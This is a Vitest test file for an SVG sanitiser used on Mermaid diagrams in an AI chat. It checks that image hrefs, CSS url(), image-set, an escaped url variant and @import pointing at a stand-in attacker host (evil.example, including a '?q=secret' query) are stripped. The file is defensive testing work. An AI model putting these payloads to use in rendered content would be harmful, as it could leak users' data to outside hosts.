// @vitest-environment jsdom
import { describe, expect, it } from 'vitest';
import { isLocalImageSrc, withoutDisallowedSvgResources } from '../imagePolicy';

// security-review-2026-10-06.md SR-6: a Mermaid diagram in the AI chat goes
// into the app's DOM, so it must not name a resource elsewhere either.

const ORIGIN = 'https://rag.example';
const allowLocal = (src: string) => isLocalImageSrc(src, ORIGIN);
const scrub = (svg: string) => withoutDisallowedSvgResources(svg, allowLocal);

describe('withoutDisallowedSvgResources', () => {
    it('drops the image of an img shape from elsewhere', () => {
        const out = scrub('<svg><g><image href="https://evil.example/p.png?q=secret" width="10"></image></g></svg>');
        expect(out).not.toContain('evil.example');
        expect(out).toContain('width="10"');
    });

    it('keeps an image from this origin and references inside the document', () => {
        const out = scrub(
            '<svg><image href="/api/fs/files/a/thumbnail"></image><path marker-end="url(#arrowhead)"></path><use xlink:href="#p"></use></svg>',
        );
        expect(out).toContain('href="/api/fs/files/a/thumbnail"');
        expect(out).toContain('marker-end="url(#arrowhead)"');
        expect(out).toMatch(/href="#p"/);
    });

    it('drops a style attribute that would fetch', () => {
        for (const style of [
            'fill:url(https://evil.example/x)',
            "background-image:url('//evil.example/x')",
            'background:image-set("https://evil.example/x" 1x)',
            'background:u\\72l(https://evil.example/x)',
        ]) {
            const out = scrub(`<svg><rect style="${style.replace(/"/g, '&quot;')}" width="1"></rect></svg>`);
            expect(out, style).not.toContain('style=');
            expect(out, style).toContain('width="1"');
        }
    });

    it('drops a <style> that would fetch and keeps one that does not', () => {
        const bad = scrub('<svg><style>#m .evil>*{background-image:url(https://evil.example/x)}</style><g></g></svg>');
        expect(bad).not.toContain('<style');
        const imported = scrub('<svg><style>@import "https://evil.example/x.css";</style></svg>');
        expect(imported).not.toContain('<style');
        const good = scrub('<svg><style>#m .node rect{fill:#eee;filter:url(#drop-shadow)}</style></svg>');
        expect(good).toContain('<style>#m .node rect{fill:#eee;filter:url(#drop-shadow)}</style>');
    });

    it('leaves a link alone: it needs a click', () => {
        expect(scrub('<svg><a href="https://example.org/">x</a></svg>')).toContain('href="https://example.org/"');
    });
});
